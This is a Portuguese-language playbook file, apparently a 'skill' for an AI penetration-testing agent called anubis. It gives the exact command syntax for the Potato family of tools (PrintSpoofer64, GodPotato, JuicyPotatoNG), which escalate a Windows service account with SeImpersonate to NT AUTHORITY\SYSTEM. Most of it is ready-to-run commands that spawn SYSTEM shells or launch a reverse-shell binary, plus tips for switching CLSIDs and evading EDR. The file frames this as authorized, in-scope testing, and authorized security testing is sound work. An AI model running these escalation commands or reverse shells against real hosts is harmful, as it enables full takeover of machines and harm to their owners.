---
name: potato
description: Estrutura exata de uso da familia Potato (PrintSpoofer64.exe, GodPotato-NET4.exe, JuicyPotatoNG) para escalar de conta de servico com SeImpersonate/SeAssignPrimaryToken ate NT AUTHORITY\SYSTEM no Windows, servido de /opt/privesc.
license: Apache-2.0
metadata:
  author: anubis
  category: post-exploitation
---

# Playbook CLI da familia Potato

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Quando voce executa comando num host Windows como conta de servico (MSSQL
``svc_sql``, IIS ``iis apppool``, ``LOCAL SERVICE``, ``NETWORK SERVICE``) e
``whoami /priv`` mostra ``SeImpersonatePrivilege`` ou
``SeAssignPrimaryTokenPrivilege`` habilitado. Essa e a rota mais direta ate SYSTEM.
A escolha do binario sai da skill ``windows-privesc``; aqui esta a sintaxe exata.

## Pré-requisitos / escopo
- Engajamento com escopo e autorizacao validos (``anubis.guard.scope``); o host ja
  comprometido precisa estar in-scope.
- ``SeImpersonate`` ou ``SeAssignPrimaryToken`` habilitado (confirme com
  ``whoami /priv``), diretorio gravavel (``C:\Windows\Temp``) e o binario servido de
  ``/opt/privesc``.
- Perfil de ruido definido: alguns Potatoes sao detectados por EDR; o objetivo e
  um PoC minimo de SYSTEM, nao persistencia.

## Procedimento
Binarios servidos pelo sandbox em ``/opt/privesc``: ``PrintSpoofer64.exe``,
``GodPotato-NET4.exe``, ``JuicyPotatoNG.exe``.

Docs oficiais:
- https://github.com/itm4n/PrintSpoofer
- https://github.com/BeichenDream/GodPotato
- https://github.com/antonioCoco/JuicyPotatoNG

Confirme o privilegio antes de qualquer coisa:
```
whoami /priv | findstr /i "Impersonate AssignPrimaryToken"
```

PrintSpoofer (``PrintSpoofer64.exe``) - primeira opcao com spooler ativo
(Windows 10 / Server 2016-2019), abusa de named pipe do Print Spooler:
```
PrintSpoofer64.exe -i -c cmd                        # shell SYSTEM interativo
PrintSpoofer64.exe -c "C:\Windows\Temp\rev.exe"     # executa um comando/binario
```
Flags: ``-i`` interativo, ``-c <cmd>`` comando a executar, ``-d <sessao>`` sessao.

GodPotato (``GodPotato-NET4.exe``) - opcao mais universal (Windows 8-11 /
Server 2012-2022), abusa de DCOM/RPC; requer .NET Framework:
```
GodPotato-NET4.exe -cmd "cmd /c whoami"             # prova rapida
GodPotato-NET4.exe -cmd "C:\Windows\Temp\rev.exe"
```
Flags: ``-cmd <linha>`` comando a executar como SYSTEM. Para alvos antigos existem
``GodPotato-NET35.exe`` e ``GodPotato-NET2.exe`` (mesma sintaxe).

JuicyPotatoNG (``JuicyPotatoNG.exe``) - quando PrintSpoofer nao serve e ha
CLSID/porta utilizavel:
```
JuicyPotatoNG.exe -t * -p "C:\Windows\Temp\rev.exe"
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"
```
Flags: ``-t <modo>`` tipo de token (``*`` tenta ambos), ``-p <programa>``,
``-a <args>``, ``-c <CLSID>`` CLSID alternativo quando o padrao e bloqueado.

Ordem de escolha (detalhe na skill ``windows-privesc``):
1. ``PrintSpoofer64.exe`` (spooler ativo, mais simples).
2. ``GodPotato-NET4.exe`` (mais universal; use quando PrintSpoofer falha).
3. ``JuicyPotatoNG.exe`` (quando ha CLSID/porta e os anteriores nao servem).
RoguePotato (nao incluso como binario unico aqui) exige redirector OXID na porta
135 a partir de um host atacante alcancavel; use so nesse cenario.

Regras criticas de correcao:
- Confirme ``SeImpersonate``/``SeAssignPrimaryToken`` como ``Enabled`` antes de
  disparar; ``Disabled`` nao funciona.
- Para prova, rode primeiro ``whoami`` (via ``-c``/``-cmd``/``-a``) e capture a
  saida ``nt authority\system`` antes de qualquer acao maior.
- Aponte reverse shell apenas para host do sandbox/escopo; nunca para fora.
- Nao deixe binario nem payload residual no alvo alem do necessario para o PoC.

Recuperacao de falha:
- PrintSpoofer falha: o spooler pode estar desativado; use ``GodPotato-NET4.exe``.
- GodPotato erro de .NET: tente a build NET35/NET2 conforme o framework instalado.
- JuicyPotatoNG com CLSID bloqueado: passe ``-c`` com outro CLSID do host (lista
  por versao de Windows na doc oficial).
- Bloqueio por EDR: reduza a janela, prefira ``-c "cmd /c <comando unico>"`` em vez
  de shell interativo.

Em caso de duvida, consulte web_search com:
`site:github.com PrintSpoofer OR GodPotato OR JuicyPotatoNG <erro ou flag>`

## Evidência a capturar
- Saida de ``whoami /priv`` confirmando o privilegio, e a saida do Potato com o
  comando exato que o gerou,
- Prova de SYSTEM (``whoami`` = nt authority\system) a partir do processo elevado,
- Nome/versao do binario servido, vinculado ao ``exploitation_graph``.

## Saída esperada
Confirmacao verificavel de ``NT AUTHORITY\SYSTEM`` a partir da conta de servico
inicial, com o comando exato, o PoC minimo e a evidencia vinculada ao finding.
